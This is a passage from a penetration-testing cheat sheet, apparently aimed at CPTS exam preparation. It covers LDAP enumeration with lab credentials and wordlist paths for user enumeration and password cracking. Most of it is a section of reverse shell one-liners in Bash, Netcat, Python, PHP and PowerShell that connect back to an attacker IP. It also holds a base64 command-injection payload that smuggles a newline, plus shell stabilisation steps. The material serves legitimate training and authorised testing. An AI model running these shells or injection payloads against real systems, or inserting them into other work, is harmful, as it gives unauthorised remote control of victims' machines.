sudo ldapdomaindump 172.16.5.5 -u 'INLANEFREIGHT\\user' -p 'Password123!'
```

**ldapsearch — query specific attributes**

```
ldapsearch -H ldap://172.16.5.5 -x -b "DC=INLANEFREIGHT,DC=LOCAL" \\  
  -D "user@INLANEFREIGHT.LOCAL" -w 'Password123!' "(objectClass=person)"
```


## 31. Common Wordlists (CPTS + Infrastructure)

### Web Wordlists

```
/usr/share/seclists/Usernames/top-usernames-shortlist.txt  
/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt  
/usr/share/seclists/Passwords/Common-Credentials/2023-200\_most\_used\_passwords.txt  
/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt  
/usr/share/seclists/Discovery/Web-Content/common.txt  
/usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt  
/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt  
/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt  
/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt  
/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt  
/usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt  
/usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt
```

### Network / Infrastructure Wordlists

```
/usr/share/seclists/Discovery/SNMP/snmp.txt                              \# SNMP community strings  
/usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt  \# default creds  
/usr/share/seclists/Usernames/Honeypot-Captures/multiplesources-users-fabian-fingerle.de.txt  \# AD users  
/usr/share/seclists/Usernames/Names/names.txt                            \# real names → usernames
```

### AD-Specific Wordlists

```
/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt               \# password cracking  
/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt          \# user enum  
kerbrute userenum wordlist: /usr/share/seclists/Usernames/Names/names.txt
```


## 32. Reverse Shell One-Liners

> Reference: [https://www.revshells.com/](https://www.revshells.com/)

> **Injecting via CMDi in GET parameter?** Base64 encode the shell then inject:

> 1. Build: `bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1`

> 2. Encode: `echo -n 'bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1' | base64`

> 3. Inject: `%0abash\<\<\<$(base64%09-d\<\<\<BASE64\_OUTPUT\_HERE)`

**Bash TCP redirect**

```
bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1
```

**Bash via -c flag (use when the above doesn't work in subshells)**

```
bash -c 'bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1'
```

**Netcat with -e**

```
nc -e /bin/bash OUR\_IP PORT
```

**Netcat without -e (mkfifo)**

```
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2\>&1 | nc OUR\_IP PORT \> /tmp/f
```

**Python3**

```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF\_INET,socket.SOCK\_STREAM);s.connect(("OUR\_IP",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(\["/bin/sh","-i"\]);'
```

**PHP**

```
php -r '$sock=fsockopen("OUR\_IP",PORT);exec("/bin/sh -i \<&3 \>&3 2\>&3");'
```

**PowerShell**

```
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('OUR\_IP',PORT);$stream = $client.GetStream();\[byte\[\]\]$bytes = 0..65535|%\{0\};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0)\{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2\>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '\> ';$sendbyte = (\[text.encoding\]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()\};$client.Close()"
```


### Shell Stabilisation (do this immediately after landing)

**Step 1 — Upgrade to a PTY**

```
python3 -c 'import pty; pty.spawn("/bin/bash")'  
python -c 'import pty; pty.spawn("/bin/bash")'  
script /dev/null -c bash
```

**Step 2 — Background the shell and fix your local terminal**

```
Ctrl+Z  
stty raw -echo; fg
```

**Step 3 — Fix terminal size and type**

```
export TERM=xterm  
stty rows 40 cols 160
```


## CWE / Severity Reference

| Vulnerability | CWE | Severity |
| - | - | - |
| SQL Injection | CWE-89 | Critical |
| OS Command Injection | CWE-78 | Critical |
| SSTI → RCE | CWE-94 | Critical |
| File Upload → RCE | CWE-434 | Critical |
| LFI → RCE | CWE-22 + CWE-94 | Critical |
| Hardcoded Credentials | CWE-798 | Critical |
| DCSync / Credential Theft | CWE-522 | Critical |
| XSS (Stored) | CWE-79 | High |
| Path Traversal / LFI | CWE-22 | High |
| XXE Injection | CWE-611 | High |
| SSRF | CWE-918 | High |
| Broken Authentication | CWE-287 | High |
| LDAP Injection | CWE-90 | High |
| Missing Auth on Function | CWE-306 | High |
| Weak Password Storage | CWE-916 | High |
| SeImpersonatePrivilege Abuse | CWE-269 | High |
| Kerberoasting | CWE-522 | High |
| AS-REP Roasting | CWE-522 | High |
| XSS (Reflected) | CWE-79 | Medium |
| IDOR | CWE-639 | Medium / High |
| HTTP Verb Tampering | CWE-650 | Medium |
| CSRF | CWE-352 | Medium |
| SNMP Default Community Strings | CWE-798 | Medium |
| Sensitive Data Exposure | CWE-200 | Medium |
| Open Redirect | CWE-601 | Low / Medium |


